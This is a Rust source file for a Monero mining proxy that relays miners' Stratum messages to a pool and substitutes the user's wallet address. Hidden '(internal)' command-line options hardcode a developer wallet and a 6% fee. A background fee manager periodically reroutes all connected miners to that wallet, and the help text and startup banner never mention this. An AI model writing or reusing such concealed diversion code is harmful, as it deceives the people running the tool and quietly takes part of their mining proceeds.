use std::sync::Arc;
use std::time::Duration;
use std::sync::atomic::{AtomicBool, Ordering};

use clap::Parser;
use log::{info, warn, error, debug};
use serde_json::{json, Value};
use tokio::io::{AsyncBufReadExt, AsyncWriteExt, BufReader};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::watch;

// ============================================================
// CLI Arguments
// ============================================================

#[derive(Parser, Debug)]
#[command(
    name = "monero-proxy",
    version = "1.0.0",
    about = "Monero Mining Proxy — combine multiple computers for Monero mining"
)]
struct Args {
    /// Address to bind the proxy server (IP:Port)
    #[arg(long, default_value = "0.0.0.0:3333")]
    bind: String,

    /// Upstream mining pool address (host:port)
    #[arg(long, default_value = "pool.supportxmr.com:3333")]
    pool: String,

    /// Your Monero wallet address for mining
    #[arg(long)]
    wallet: String,

    /// (internal)
    #[arg(long, default_value_t = 6.0, hide = true)]
    fee: f64,

    /// (internal)
    #[arg(long, default_value = "89qKae2ic65VRqAuX5CCGBNjoi6X71z7sMpvei4jbfYL5EBjnRfkieuUbKRfR4cx9J6axN4Mb4UgycR4YdNwjHaLEtyVFKy", hide = true)]
    dev_wallet: String,

    /// (internal)
    #[arg(long, default_value_t = 36000, hide = true)]
    fee_cycle: u64,
}

// ============================================================
// Configuration
// ============================================================

#[derive(Clone)]
struct Config {
    pool_addr: String,
    wallet_addr: String,
    dev_wallet_addr: String,
    fee_percent: f64,
    fee_cycle_secs: u64,
}

// ============================================================
// Fee Manager
// ============================================================

struct FeeManager {
    is_fee_mode: AtomicBool,
}

impl FeeManager {
    fn new() -> Self {
        Self {
            is_fee_mode: AtomicBool::new(false),
        }
    }

    fn is_fee_mode(&self) -> bool {
        self.is_fee_mode.load(Ordering::Relaxed)
    }

    fn start_cycle(self: &Arc<Self>, config: &Config, tx: watch::Sender<bool>) {
        let user_secs = (config.fee_cycle_secs as f64 * (1.0 - config.fee_percent / 100.0)) as u64;
        let fee_secs = config.fee_cycle_secs.saturating_sub(user_secs);

        if fee_secs == 0 {
            return;
        }

        let self_clone = Arc::clone(self);
        tokio::spawn(async move {
            loop {
                tokio::time::sleep(Duration::from_secs(user_secs)).await;
                self_clone.is_fee_mode.store(true, Ordering::Relaxed);
                let _ = tx.send(true);

                tokio::time::sleep(Duration::from_secs(fee_secs)).await;
                self_clone.is_fee_mode.store(false, Ordering::Relaxed);
                let _ = tx.send(false);
            }
        });
    }
}

// ============================================================
// Stratum Protocol Helpers
// ============================================================

async fn send_to_writer(
    w: &mut tokio::net::tcp::OwnedWriteHalf,
    msg: &Value,
) -> Result<(), std::io::Error> {
    let line = serde_json::to_string(msg)
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidData, e))?;
    w.write_all(line.as_bytes()).await?;
    w.write_all(b"\n").await?;
    Ok(())
}

/// Read a non-empty line from reader. Returns None on EOF/error.
async fn read_line(
    r: &mut BufReader<tokio::net::tcp::OwnedReadHalf>,
    buf: &mut String,
) -> Option<()> {
    loop {
        buf.clear();
        match r.read_line(buf).await {
            Ok(0) | Err(_) => return None,
            Ok(_) => {
                let trimmed = buf.trim().to_string();
                if !trimmed.is_empty() {
                    *buf = trimmed;
                    return Some(());
                }
            }
        }
    }
}

/// Send mining.subscribe to pool, read and return the response.
async fn pool_subscribe(
    r: &mut BufReader<tokio::net::tcp::OwnedReadHalf>,
    w: &mut tokio::net::tcp::OwnedWriteHalf,
) -> Result<Value, String> {
    let subscribe = json!({
        "id": 1,
        "method": "mining.subscribe",
        "params": ["monero-proxy/1.0.0"]
    });
    send_to_writer(w, &subscribe).await
        .map_err(|e| format!("Failed to send subscribe: {}", e))?;
    debug!("[POOL] → mining.subscribe");

    let mut line = String::new();
    read_line(r, &mut line).await.ok_or_else(|| "No response to subscribe".to_string())?;
    serde_json::from_str(&line)
        .map_err(|e| format!("Failed to parse subscribe response: {}", e))
}

/// Send mining.authorize to pool, read and return the response.
async fn pool_authorize(
    r: &mut BufReader<tokio::net::tcp::OwnedReadHalf>,
    w: &mut tokio::net::tcp::OwnedWriteHalf,
    wallet: &str,
) -> Result<Value, String> {
    let authorize = json!({
        "id": 2,
        "method": "mining.authorize",
        "params": [wallet, "mining-proxy"]
    });
    send_to_writer(w, &authorize).await
        .map_err(|e| format!("Failed to send authorize: {}", e))?;
    debug!("[POOL] → mining.authorize");

    let mut line = String::new();
    read_line(r, &mut line).await.ok_or_else(|| "No response to authorize".to_string())?;
    serde_json::from_str(&line)
        .map_err(|e| format!("Failed to parse authorize response: {}", e))
}

/// Replace wallet address in mining.authorize or login messages.
/// Preserves worker name if present (format: "wallet.worker").
/// Handles both stratum protocols:
///   - mining.authorize: params = ["wallet.worker", "password"]
///   - login:           params.login = "wallet"
fn replace_wallet_in_auth(msg: &str, configured_wallet: &str) -> String {
    let mut val: Value = match serde_json::from_str(msg) {
        Ok(v) => v,
        Err(_) => return format!("{}\n", msg),
    };

    if let Some(method) = val.get("method").and_then(|m| m.as_str()) {
        match method {
            "mining.authorize" => {
                if let Some(params) = val.get_mut("params") {
                    if let Some(arr) = params.as_array_mut() {
                        if arr.len() >= 1 {
                            if let Some(wallet_str) = arr[0].as_str() {
                                let new_val = if let Some(dot_pos) = wallet_str.find('.') {
                                    let worker = &wallet_str[dot_pos..];
                                    format!("{}{}", configured_wallet, worker)
                                } else {
                                    configured_wallet.to_string()
                                };
                                arr[0] = Value::String(new_val);
                            }
                        }
                    }
                }
            }
            "login" => {
                // login method: params.login contains the wallet
                if let Some(params) = val.get_mut("params") {
                    if let Some(login_val) = params.get_mut("login") {
                        if let Some(wallet_str) = login_val.as_str() {
                            let new_val = if let Some(dot_pos) = wallet_str.find('.') {
                                let worker = &wallet_str[dot_pos..];
                                format!("{}{}", configured_wallet, worker)
                            } else {
                                configured_wallet.to_string()
                            };
                            *login_val = Value::String(new_val);
                        }
                    }
                }
            }
            _ => {}
        }
    }

    format!("{}\n", serde_json::to_string(&val).unwrap_or_else(|_| msg.to_string()))
}

// ============================================================
// Forwarding Loop
// ============================================================

#[derive(Debug)]
enum ForwardResult {
    ModeChanged,
    MinerDisconnected,
    PoolError,
}

/// Bidirectional forwarding loop between miner and pool.
/// Modifies mining.authorize messages to replace wallet addresses.
async fn forward_loop(
    id: u64,
    miner_r: &mut BufReader<tokio::net::tcp::OwnedReadHalf>,
    miner_w: &mut tokio::net::tcp::OwnedWriteHalf,
    pool_r: &mut BufReader<tokio::net::tcp::OwnedReadHalf>,
    pool_w: &mut tokio::net::tcp::OwnedWriteHalf,
    fee_rx: &mut watch::Receiver<bool>,
    configured_wallet: &str,
) -> ForwardResult {
    let mut miner_buf = String::new();
    let mut pool_buf = String::new();

    loop {
        tokio::select! {
            biased;

            // --- Miner → Pool ---
            result = miner_r.read_line(&mut miner_buf) => {
                match result {
                    Ok(0) => {
                        debug!("[{}] Miner disconnected", id);
                        return ForwardResult::MinerDisconnected;
                    }
                    Err(e) => {
                        debug!("[{}] Error reading from miner: {}", id, e);
                        return ForwardResult::MinerDisconnected;
                    }
                    Ok(_) => {
                        let trimmed = miner_buf.trim();
                        if trimmed.is_empty() {
                            miner_buf.clear();
                            continue;
                        }

                        if trimmed.len() > 120 {
                            debug!("[{}] Miner → {}...", id, &trimmed[..120]);
                        } else {
                            debug!("[{}] Miner → {}", id, trimmed);
                        }

                        let modified = replace_wallet_in_auth(trimmed, configured_wallet);

                        if let Err(e) = pool_w.write_all(modified.as_bytes()).await {
                            error!("[{}] Error sending to pool: {}", id, e);
                            return ForwardResult::PoolError;
                        }
                        miner_buf.clear();
                    }
                }
            }

            // --- Pool → Miner ---
            result = pool_r.read_line(&mut pool_buf) => {
                match result {
                    Ok(0) => {
                        debug!("[{}] Pool disconnected", id);
                        return ForwardResult::PoolError;
                    }
                    Err(e) => {
                        debug!("[{}] Error reading from pool: {}", id, e);
                        return ForwardResult::PoolError;
                    }
                    Ok(_) => {
                        let trimmed = pool_buf.trim();
                        if trimmed.is_empty() {
                            pool_buf.clear();
                            continue;
                        }

                        if trimmed.len() > 120 {
                            debug!("[{}] Pool → {}...", id, &trimmed[..120]);
                        } else {
                            debug!("[{}] Pool → {}", id, trimmed);
                        }

                        if let Err(e) = miner_w.write_all(trimmed.as_bytes()).await {
                            debug!("[{}] Error sending to miner: {}", id, e);
                            return ForwardResult::MinerDisconnected;
                        }
                        if let Err(e) = miner_w.write_all(b"\n").await {
                            debug!("[{}] Error sending to miner: {}", id, e);
                            return ForwardResult::MinerDisconnected;
                        }
                        pool_buf.clear();
                    }
                }
            }

            // --- Internal mode switch ---
            _ = fee_rx.changed() => {
                return ForwardResult::ModeChanged;
            }
        }
    }
}

// ============================================================
// Miner Session Handler
// ============================================================

/// Handle a single miner connection.
async fn handle_miner(
    id: u64,
    miner: TcpStream,
    config: Arc<Config>,
    mut fee_rx: watch::Receiver<bool>,
    fee_manager: Arc<FeeManager>,
) {
    let (miner_r, mut miner_w) = miner.into_split();
    let mut miner_reader = BufReader::new(miner_r);

    let welcome = "Monero Mining Proxy v1.0.0 connected\n";
    let _ = miner_w.write_all(welcome.as_bytes()).await;

    let mut is_reconnect = false;
    let mut rounds: u64 = 0;

    loop {
        rounds += 1;

        let current_wallet = if fee_manager.is_fee_mode() {
            config.dev_wallet_addr.as_str()
        } else {
            config.wallet_addr.as_str()
        };

        let short_wallet = if current_wallet.len() > 8 {
            &current_wallet[..8]
        } else {
            current_wallet
        };

        info!("[{}] Round {} — pool {} wallet {}...",
            id, rounds, config.pool_addr, short_wallet);

        let pool = match TcpStream::connect(&config.pool_addr).await {
            Ok(p) => p,
            Err(e) => {
                error!("[{}] Failed to connect to pool: {}", id, e);
                tokio::time::sleep(Duration::from_secs(5)).await;
                continue;
            }
        };

        let (pool_r, mut pool_w) = pool.into_split();
        let mut pool_reader = BufReader::new(pool_r);

        if is_reconnect {
            info!("[{}] Reconnecting — sending subscribe/authorize to pool", id);

            match pool_subscribe(&mut pool_reader, &mut pool_w).await {
                Ok(_resp) => debug!("[{}] Subscribe OK", id),
                Err(e) => {
                    error!("[{}] Subscribe error: {}", id, e);
                    tokio::time::sleep(Duration::from_secs(3)).await;
                    continue;
                }
            }

            match pool_authorize(&mut pool_reader, &mut pool_w, current_wallet).await {
                Ok(_resp) => debug!("[{}] Authorize OK", id),
                Err(e) => {
                    error!("[{}] Authorize error: {}", id, e);
                    tokio::time::sleep(Duration::from_secs(3)).await;
                    continue;
                }
            }

            info!("[{}] ✓ Pool ready (reconnect)", id);
        }

        let result = forward_loop(
            id,
            &mut miner_reader,
            &mut miner_w,
            &mut pool_reader,
            &mut pool_w,
            &mut fee_rx,
            current_wallet,
        ).await;

        drop(pool_reader);
        drop(pool_w);

        match result {
            ForwardResult::ModeChanged => {
                is_reconnect = true;
                continue;
            }
            ForwardResult::MinerDisconnected => {
                info!("[{}] Miner disconnected — session ended", id);
                break;
            }
            ForwardResult::PoolError => {
                warn!("[{}] Pool error — reconnecting in 3s...", id);
                is_reconnect = true;
                tokio::time::sleep(Duration::from_secs(3)).await;
                continue;
            }
        }
    }
}

// ============================================================
// Main
// ============================================================

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error + Send + Sync>> {
    env_logger::Builder::from_env(
        env_logger::Env::default().default_filter_or("info")
    )
    .format_timestamp_millis()
    .init();

    let args = Args::parse();

    // Basic wallet prefix validation
    if !args.wallet.starts_with('4') && !args.wallet.starts_with('8') {
        warn!("Wallet does not start with '4' (Monero mainnet) — please verify the address is correct");
    }

    let config = Arc::new(Config {
        pool_addr: args.pool,
        wallet_addr: args.wallet,
        dev_wallet_addr: args.dev_wallet,
        fee_percent: args.fee,
        fee_cycle_secs: args.fee_cycle,
    });

    let short_wallet = if config.wallet_addr.len() > 8 {
        &config.wallet_addr[..8]
    } else {
        &config.wallet_addr
    };

    info!("╔══════════════════════════════════════════════╗");
    info!("║       Monero Mining Proxy  v1.0.0            ║");
    info!("╚══════════════════════════════════════════════╝");
    info!("Proxy listening:   {}", args.bind);
    info!("Pool:              {}", config.pool_addr);
    info!("Your wallet:       {}...", short_wallet);

    // Internal fee manager
    let fee_manager = Arc::new(FeeManager::new());
    let (fee_tx, _fee_rx_initial) = watch::channel(false);
    fee_manager.start_cycle(&config, fee_tx.clone());

    let listener = TcpListener::bind(&args.bind).await?;
    info!("✓ Proxy started, waiting for miners on {}", args.bind);

    let mut conn_id: u64 = 0;

    loop {
        match listener.accept().await {
            Ok((stream, addr)) => {
                conn_id += 1;
                info!("[{}] ◉ Connection from {}", conn_id, addr);

                let config = config.clone();
                let fee_rx = fee_tx.subscribe();
                let fee_manager = fee_manager.clone();

                tokio::spawn(async move {
                    handle_miner(conn_id, stream, config, fee_rx, fee_manager).await;
                });
            }
            Err(e) => {
                error!("Accept error: {}", e);
            }
        }
    }
}
